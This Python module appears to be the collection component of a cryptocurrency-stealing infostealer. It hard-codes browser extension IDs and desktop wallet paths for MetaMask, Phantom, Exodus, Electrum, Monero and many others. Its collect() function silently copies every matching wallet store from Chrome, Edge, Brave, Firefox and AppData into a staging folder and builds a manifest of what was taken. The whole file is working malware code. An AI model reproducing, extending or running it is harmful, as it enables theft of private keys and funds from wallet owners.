import os
import shutil
from pathlib import Path

# Chrome extension IDs
_CHROME_EXT = {
    "metamask":       "nkbihfbeogaeaoehlefnkodbefgpgknn",
    "phantom":        "bfnaelmomeimhlpmgjnjophhpkkoljpa",
    "trust":          "egjidjbpglichdcondbcbdnbeeppgdph",
    "binance":        "fhbohimaelbohpjbbldcngcnapndodjp",
    "coinbase":       "hnfanknocfeofbddgcijnmhnfnkdnaad",
    "coin98":         "aeachknmefphepccionboohckonoeemg",
    "exodus_web":     "jfdomlhdbbkmjgecfcihjiaonhbofcom",
    "braavos":        "jonciaonhcbjceolcifcpllfbcoocmno",
    "ronin":          "fnjhmkhhmhbkcbmpjdccbeicfkdgjgmm",
    "keplr":          "dmkamcknogkgcdfhhbddcghachkejeap",
    "petra":          "ejjladinnckdgjemegbndongefcgjbpp",
    "martian":        "efbglgofoippbgcjepnhiblaibcnclgk",
    "core":           "flpiciilemghbmfalicajoolhkkenfel",
    "slope":          "pocmplpaccanhmnllbbkpgfliimjljf",
    "sui_wallet":     "opcgpfmipidbgpenhmajoajpbobppdil",
}

_FIREFOX_EXT = {
    "metamask":       "webextension@metamask.io",
    "phantom":        "phantom@phantom.app",
    "trust":          "extension@trustwallet.com",
}

_DESKTOP_WALLETS = {
    "Exodus":         ("APPDATA",       r"Exodus\exodus.wallet"),
    "Electrum":       ("APPDATA",       r"Electrum\wallets"),
    "Electrum-LTC":   ("APPDATA",       r"Electrum-LTC\wallets"),
    "Atomic":         ("APPDATA",       r"Atomic\Local Storage\leveldb"),
    "Coinomi":        ("APPDATA",       r"Coinomi\Coinomi\wallets"),
    "Ethereum":       ("APPDATA",       r"Ethereum\keystore"),
    "Bitcoin":        ("APPDATA",       r"Bitcoin\wallets"),
    "Litecoin":       ("APPDATA",       r"Litecoin\wallets"),
    "Monero":         ("APPDATA",       r"Monero\wallets"),
    "Zcash":          ("APPDATA",       r"Zcash"),
    "TronLink":       ("APPDATA",       r"TronLink"),
    "Guarda":         ("APPDATA",       r"Guarda"),
    "BinanceChain":   ("APPDATA",       r"Binance\Chain"),
    "TrustWallet":    ("APPDATA",       r"Trust Wallet"),
    "Jaxx":           ("APPDATA",       r"Jaxx\Local Storage"),
    "Armory":         ("APPDATA",       r"Armory"),
    "Wasabi":         ("APPDATA",       r"WalletWasabi\Client\Wallets"),
    "Sparrow":        ("APPDATA",       r"Sparrow\wallets"),
    "BTCPay":         ("APPDATA",       r"BTCPayServer"),
}

def _collect_extension_stores(stores: list[Path], ext_ids: dict[str, str], dest: Path) -> list[dict]:
    out = []
    for ext_name, ext_id in ext_ids.items():
        for store in stores:
            candidate = store / ext_id
            if candidate.exists():
                target = dest / f"{store.parent.parent.name}_{ext_name}_{ext_id}"
                shutil.copytree(candidate, target, dirs_exist_ok=True)
                out.append({"name": ext_name, "id": ext_id, "src": str(candidate)})
    return out

def collect(dest_dir: Path) -> dict:
    """
    Copies all wallet material into dest_dir/wallets/.
    Returns manifest dict.
    """
    dest_dir.mkdir(parents=True, exist_ok=True)
    wallet_root = dest_dir / "wallets"
    wallet_root.mkdir(exist_ok=True)

    manifest = {"extensions": [], "desktop": [], "errors": []}

    # --- Chrome extension wallets ---
    local = os.getenv("LOCALAPPDATA")
    if local:
        chrome_stores = list((Path(local) / "Google" / "Chrome" / "User Data").rglob("Local Extension Settings"))
        chrome_stores += list((Path(local) / "Microsoft" / "Edge" / "User Data").rglob("Local Extension Settings"))
        chrome_stores += list((Path(local) / "BraveSoftware" / "Brave-Browser" / "User Data").rglob("Local Extension Settings"))
        manifest["extensions"] += _collect_extension_stores(chrome_stores, _CHROME_EXT, wallet_root)

    # --- Firefox extension wallets ---
    roaming = os.getenv("APPDATA")
    if roaming:
        ff_stores = list((Path(roaming) / "Mozilla" / "Firefox" / "Profiles").rglob("storage/default"))
        manifest["extensions"] += _collect_extension_stores(ff_stores, _FIREFOX_EXT, wallet_root)

    # --- Desktop wallets ---
    for name, (env, sub) in _DESKTOP_WALLETS.items():
        base = os.getenv(env)
        if not base:
            continue
        src = Path(base) / sub
        if not src.exists():
            continue
        try:
            target = wallet_root / f"desktop_{name}"
            shutil.copytree(src, target, dirs_exist_ok=True)
            manifest["desktop"].append({"name": name, "src": str(src)})
        except Exception as e:
            manifest["errors"].append(f"{name}: {e}")

    return manifest
